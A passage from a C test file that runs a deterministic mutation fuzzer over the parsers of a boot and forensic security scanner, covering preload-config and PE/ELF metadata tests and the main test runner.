    for (size_t i = 0; i < sizeof(seeds) / sizeof(seeds[0]); i++) {
        size_t n = strlen(seeds[i].text);
        memcpy(g_seed_a, seeds[i].text, n + 1);
        memset(&res, 0, sizeof(res));
        preload_scan_conf_buffer(seeds[i].kind, "/nonexistent-bootle-fuzz", "/nonexistent-bootle-fuzz/etc/pam.d/sshd",
                                 (char *)g_seed_a, n, &res);
        ASSERT_TRUE(res.threats_detected > 0, "Preload config seed reaches a finding");
        g_conf_kind = seeds[i].kind;
        static const fuzz_region_t hot[] = {{0, 60}};
        fuzz_seed_t seed = {(const uint8_t *)seeds[i].text, n, hot, 1};
        ASSERT_TRUE(fuzz_run(target_preload_conf, &seed, 1, 0x9E3779B97F4A7C15ULL + i), "Preload config fuzz run");
    }
    TEST_PASS("test_fuzz_preload_conf");
}

static void test_fuzz_inspect_meta(void) {
    TEST_START("test_fuzz_inspect_meta");
    static uint8_t pe[FUZZ_MAX_LEN], e64[FUZZ_MAX_LEN], e32[FUZZ_MAX_LEN], sig[FUZZ_MAX_LEN];
    size_t lpe = ifx_pe_imports(pe, sizeof(pe)), l64 = ifx_elf(e64, sizeof(e64), true), l32 = ifx_elf(e32, sizeof(e32), false);
    size_t lsig = sign_pe(sig, sizeof(sig));
    inspect_parse_meta(pe, lpe, &g_meta);
    ASSERT_TRUE(g_meta.import_count == 2 && g_meta.entry_offset == 0x210, "PE seed reaches imports and entry");
    inspect_parse_meta(e64, l64, &g_meta);
    ASSERT_TRUE(g_meta.import_count == 2 && g_meta.entry_offset == 0x100, "ELF64 seed reaches DT_NEEDED and .dynsym");
    inspect_parse_meta(e32, l32, &g_meta);
    ASSERT_TRUE(g_meta.import_count == 2 && g_meta.entry_offset == 0x100, "ELF32 seed reaches DT_NEEDED and .dynsym");
    inspect_parse_meta(sig, lsig, &g_meta);
    ASSERT_TRUE(lsig > 0 && strcmp(g_meta.signer, "CN=Bootle Test") == 0, "Signed seed reaches the signer");

    static const fuzz_region_t hot_pe[] = {{0x80, 0x170}, {0x300, 0x20}, {0x380, 0x10}, {0x400, 0x50}};
    static const fuzz_region_t hot_elf[] = {{0, 0xb0}, {0x200, 0x60}, {0x300, 0x140}};
    static const fuzz_region_t hot_sig[] = {{0x80, 0x170}, {0x300, 0x100}};
    fuzz_seed_t seeds[] = {{pe, lpe, hot_pe, 4}, {e64, l64, hot_elf, 3}, {e32, l32, hot_elf, 3}, {sig, lsig, hot_sig, 2}};
    ASSERT_TRUE(fuzz_run(target_inspect_meta, seeds, 4, 0x94D049BB133111EBULL), "Inspect metadata fuzz run");
    TEST_PASS("test_fuzz_inspect_meta");
}

int main(void) {
    logger_init(LOG_LEVEL_CRITICAL, NULL); // parsers log per call; keep 9k iterations quiet and fast
    printf("\n--- Running Deterministic Parser Mutation Fuzzer (%d iterations/parser) ---\n", FUZZ_ITERATIONS);
    test_fuzz_elf_parser();
    test_fuzz_uefi_parser();
    test_fuzz_catalog();
    test_fuzz_mbr_auditor();
    test_fuzz_vbr_auditor();
    test_fuzz_gap_auditor();
    test_fuzz_initramfs_parser();
    test_fuzz_baseline_parser();
    test_fuzz_tpm_log();
    test_fuzz_ifd();
    test_fuzz_volatility();
    test_fuzz_drives_json();
    test_fuzz_mdadm_uuid();
    test_fuzz_xrandr_output();
    test_fuzz_usb_uevent();
    test_fuzz_bootle_meta();
    test_fuzz_usb_hw_id();
    test_fuzz_yara_version();
    test_fuzz_reg_hive();
    test_fuzz_evtx();
    test_fuzz_command();
    test_fuzz_task_xml();
    test_fuzz_system_text();
    test_fuzz_mft();
    test_fuzz_inspect_meta();
    logger_init((log_level_t)(LOG_LEVEL_CRITICAL + 1), NULL);  // every finding logs at CRITICAL
    test_fuzz_preload_conf();
    TEST_SUMMARY();
    return 0;
}
